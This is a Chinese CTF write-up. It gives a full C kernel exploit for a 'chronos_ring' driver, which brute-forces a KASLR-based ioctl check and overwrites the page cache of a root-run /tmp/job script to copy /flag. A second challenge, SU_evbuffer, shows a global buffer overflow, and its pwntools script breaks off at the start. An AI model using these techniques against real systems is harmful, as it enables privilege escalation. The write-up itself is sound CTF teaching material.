打开目标文件 ：在用户态以只读权限打开文件： int fd = open("/tmp/job", O_RDONLY);

初始化 Buffer ：调用 ioctl(dev_fd, 4097) 初始化 chronos_ring 的内核缓冲区。

绕过检查 ：调用 ioctl(dev_fd, 4098, &magic_data) 绕过基于 KASLR ( kfree 地址) 的异或校验，我们可以使用爆破的方式破解检查。

绑定文件缓存 ：调用 ioctl(dev_fd, 4100, &fd) ，让内核模块获取 /tmp/job 的页缓存。

创建视图并写入恶意代码 ： 构造恶意 Shell 脚本代码（如 #!/bin/sh\ncp /flag /tmp/flag\nchmod 777 /tmp/flag\n ）。 调用 ioctl(dev_fd, 4101) 和 ioctl(dev_fd, 4104) ，利用内核模块提供的 memcpy 和 set_page_dirty() ，将恶意代码强制写入 /tmp/job 的页缓存中。

构造恶意 Shell 脚本代码（如 #!/bin/sh\ncp /flag /tmp/flag\nchmod 777 /tmp/flag\n ）。

调用 ioctl(dev_fd, 4101) 和 ioctl(dev_fd, 4104) ，利用内核模块提供的 memcpy 和 set_page_dirty() ，将恶意代码强制写入 /tmp/job 的页缓存中。

exp

```cpp
#
include
 
"kernelpwn.h"

// --- IOCTL Macros ---

#
define
 
CHRONOS_ALLOC
 
4097

#
define
 
CHRONOS_AUTH
 
4098

#
define
 
CHRONOS_PIN_PAGE
 
4099

#
define
 
CHRONOS_FILE_CACHE
 
4100
 

#
define
 
CHRONOS_CREATE_VIEW
 
4101
 

#
define
 
CHRONOS_FREE_CACHE
 
4102

#
define
 
CHRONOS_WRITE_BUF
 
4103

#
define
 
CHRONOS_SYNC_VIEW
 
4104

#
define
 
CHRONOS_INFO_LEAK
 
4105

#
define
 
CHRONOS_DESTROY
 
4106

struct
 
arg_4098
 
{

 
uint64_t
 src
;

 
uint64_t
 v61
;

}
;

int
 seq_fd
[
0x20
]
;

struct
 
arg_sync
 
{

 
uint64_t
 dummy
;
 
// 占位

 
uint32_t
 size
;
 
// 拷贝大小

 
uint32_t
 offset
;
 
// 内存偏移

}
;

void
 
bypass_kaslr_check
(
int
 fd
)
 
{

 
uint64_t
 target 
=
 
0xF372FE94F82B3C6EULL
;

 
int
 success 
=
 
0
;

 
 
printf
(
"[*] Starting KASLR magic check brute-force...\n"
)
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
2048
;
 i
++
)
 
{

 
uint64_t
 base_2mb 
=
 
0xffffffff80000000ULL
 
+
 
(
(
uint64_t
)
i 
*
 
0x200000ULL
)
;

 
uint64_t
 k 
=
 
(
base_2mb 
>>
 
4
)
 
&
 
0xFFFFFFFFFFFE0000ULL
;

 
 
struct
 
arg_4098
 payload 
=
 
{
0
}
;

 payload
.
v61 
=
 
0
;
 
 payload
.
src 
=
 target 
^
 k
;
 
 
 
if
 
(
ioctl
(
fd
,
 CHRONOS_AUTH
,
 
&
payload
)
 
==
 
0
)
 
{

 
printf
(
"[+] KASLR bypassed successfully!\n"
)
;

 
printf
(
"[+] Discovered kernel text 2MB base: 0x%lx\n"
,
 base_2mb
)
;

 success 
=
 
1
;

 
break
;

 
}

 
}

 
if
 
(
!
success
)
 
{

 
printf
(
"[-] Failed to bypass KASLR check.\n"
)
;

 
exit
(
-
1
)
;

 
}

}

void
 
exploit
(
)

{

 
int
 target_fd
,
 job_fd
;

 
char
 
*
p
;

 target_fd 
=
 
open
(
"/dev/chronos_ring"
,
 O_RDWR
)
;

 job_fd 
=
 
open
(
"/tmp/job"
,
 O_RDONLY
)
;

 
if
 
(
target_fd 
<
 
0
 
||
 job_fd 
<
 
0
)
 
{

 
perror
(
"[-] open failed"
)
;

 
exit
(
-
1
)
;

 
}

 
printf
(
"[*] Allocating kernel buffer...\n"
)
;

 
if
 
(
ioctl
(
target_fd
,
 CHRONOS_ALLOC
,
 
0
)
 
<
 
0
)
 
{

 
perror
(
"[-] ioctl alloc"
)
;

 
exit
(
-
1
)
;

 
}

 
bypass_kaslr_check
(
target_fd
)
;

 
printf
(
"[*] Mapping physical page to user space...\n"
)
;

 p 
=
 
mmap
(
NULL
,
 
0x1000
,
 PROT_READ 
|
 PROT_WRITE
,
 MAP_SHARED
,
 target_fd
,
 
0
)
;

 
if
 
(
p 
==
 MAP_FAILED
)
 
{

 
perror
(
"[-] mmap failed"
)
;

 
exit
(
-
1
)
;

 
}

 
const
 
char
*
 payload 
=
 
"#!/bin/sh\ncat /flag > /tmp/flag\nchmod 777 /tmp/flag\n"
;

 
strcpy
(
p
,
 payload
)
;

 
uint32_t
 payload_len 
=
 
strlen
(
payload
)
;

 
printf
(
"[+] Wrote payload to mapped region.\n"
)
;

 
printf
(
"[*] Binding /tmp/job page cache...\n"
)
;

 
uint64_t
 fd_arg 
=
 job_fd
;

 
if
 
(
ioctl
(
target_fd
,
 CHRONOS_FILE_CACHE
,
 
&
fd_arg
)
 
<
 
0
)
 
{

 
perror
(
"[-] ioctl file cache"
)
;

 
exit
(
-
1
)
;

 
}

 
printf
(
"[*] Pinning dummy user page to satisfy View checks...\n"
)
;

 
void
 
*
dummy_page 
=
 
mmap
(
NULL
,
 
0x1000
,
 PROT_READ 
|
 PROT_WRITE
,
 MAP_PRIVATE 
|
 MAP_ANONYMOUS
,
 
-
1
,
 
0
)
;

 
uint64_t
 dummy_arg 
=
 
(
uint64_t
)
dummy_page
;

 
if
 
(
ioctl
(
target_fd
,
 CHRONOS_PIN_PAGE
,
 
&
dummy_arg
)
 
<
 
0
)
 
{

 
perror
(
"[-] ioctl pin page"
)
;

 
exit
(
-
1
)
;

 
}

 
printf
(
"[*] Creating View...\n"
)
;

 
if
 
(
ioctl
(
target_fd
,
 CHRONOS_CREATE_VIEW
,
 
0
)
 
<
 
0
)
 
{

 
perror
(
"[-] ioctl create view"
)
;

 
exit
(
-
1
)
;

 
}

 
printf
(
"[*] Syncing payload to /tmp/job cache...\n"
)
;

 
struct
 
arg_sync
 sync_payload 
=
 
{
0
}
;

 sync_payload
.
size 
=
 payload_len
;

 sync_payload
.
offset 
=
 
0
;

 
 
if
 
(
ioctl
(
target_fd
,
 CHRONOS_SYNC_VIEW
,
 
&
sync_payload
)
 
<
 
0
)
 
{

 
perror
(
"[-] ioctl sync view"
)
;

 
exit
(
-
1
)
;

 
}

 
printf
(
"[+] Overwrite successful! Waiting for root helper loop (max 4 seconds)...\n"
)
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
5
;
 i
++
)
 
{

 
sleep
(
1
)
;

 
int
 flag_fd 
=
 
open
(
"/tmp/flag"
,
 O_RDONLY
)
;

 
if
 
(
flag_fd 
>=
 
0
)
 
{

 
char
 flag_buf
[
256
]
 
=
 
{
0
}
;

 
read
(
flag_fd
,
 flag_buf
,
 
sizeof
(
flag_buf
)
 
-
 
1
)
;

 
printf
(
"\n[+++++++++++++++ FLAG +++++++++++++++]\n"
)
;

 
printf
(
"%s"
,
 flag_buf
)
;

 
printf
(
"[++++++++++++++++++++++++++++++++++++]\n"
)
;

 
close
(
flag_fd
)
;

 
exit
(
0
)
;

 
}

 
printf
(
"."
)
;

 
fflush
(
stdout
)
;

 
}

 
printf
(
"\n[-] Timeout. Something went wrong...\n"
)
;

}

int
 
main
(
)

{

 
exploit
(
)
;

 
return
 
0
;

}
```

### SU_evbuffer

0x13A4 处的函数 send_data_with_hostname 的 recv_len 用户可控，a1 参数是 &unk_4078，当 recv_len 很大时将导致全局变量溢出。

```cpp
// 0x13A4

unsigned
 __int64 __fastcall 
send_data_with_hostname
(
__int64 a1
,
 _BYTE 
*
a2
,
 
int
 recv_len
,
 
const
 
struct
 
sockaddr
 
*
a4
)

{

 
.
.
.

 v14 
=
 
__readfsqword
(
0x28u
)
;

 
if
 
(
 recv_len 
>
 
0
 
)

 
{

 a2
[
recv_len
]
 
=
 
0
;

 s 
=
 
malloc
(
0x50uLL
)
;

 
if
 
(
 s 
)

 
{

 
memset
(
s
,
 
0
,
 
0x50uLL
)
;

 
if
 
(
 
inet_pton
(
2
,
 a2
,
 
(
char
 
*
)
s 
+
 
4
)
 
)

 
{

 
.
.
.

 
memcpy
(
(
void
 
*
)
a1
,
 a2
,
 recv_len
)
;

 
.
.
.

}
```

利用脚本：

```python
#!/usr/bin/env python3

# -*- coding:utf-8 -*-

from
 pwn 
import
 
*

context
.
clear
(
arch
=
'amd64'
,
 os
=
'linux'
,
 log_level
=<
```
